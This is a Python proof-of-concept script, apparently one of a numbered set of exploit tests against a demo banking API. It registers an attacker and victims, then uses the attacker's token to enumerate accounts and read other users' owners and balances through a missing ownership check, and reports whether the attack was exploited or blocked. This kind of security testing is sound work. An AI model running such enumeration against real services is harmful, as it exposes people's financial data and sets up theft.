#!/usr/bin/env python3
"""FLAW: GET /accounts/{id} authenticates the caller but never checks ownership, letting
any user enumerate every account id, owner and balance in the bank to pick targets."""
import httpx

from _common import BASE, TIMEOUT, banner, register, verdict

banner("06 - Unauthorized account read / full ledger enumeration",
       "get_account() takes Depends(current_user) but never compares row['owner_id'] to user")

attacker, atk_h = register("attacker")
victims = [register("victim")[0] for _ in range(3)]
print(f"\n  attacker owns only account {attacker}")
print(f"  three unrelated accounts exist: {victims}")

print("\n  walking /accounts/{id} with the attacker's token:")
seen, refused = [], {}
for aid in range(1, max(victims) + 1):
    r = httpx.get(f"{BASE}/accounts/{aid}", headers=atk_h, timeout=TIMEOUT)
    if r.status_code == 200:
        row = r.json()
        seen.append(row["id"])
        if row["id"] in victims or row["id"] == attacker:
            mark = "  <- ours" if row["id"] == attacker else "  <- someone else's"
            print(f"    account {row['id']:>3}  owner {row['owner_id']:>3}  balance {row['balance']}{mark}")
    else:
        refused[aid] = r.status_code

foreign = [aid for aid in seen if aid != attacker]
print(f"\n  read {len(seen)} accounts, {len(foreign)} of which belong to other users")

verdict(
    exploited=set(victims) <= set(foreign),
    blocked=seen == [attacker] and all(refused.get(v) in (403, 404) for v in victims),
    how=f"enumerated {len(seen)} accounts and {len(foreign)} foreign balances with one "
        f"low-privilege token - the target selection step for exploits 01-05",
    why=f"the attacker can read account {attacker}, their own, and nothing else",
)
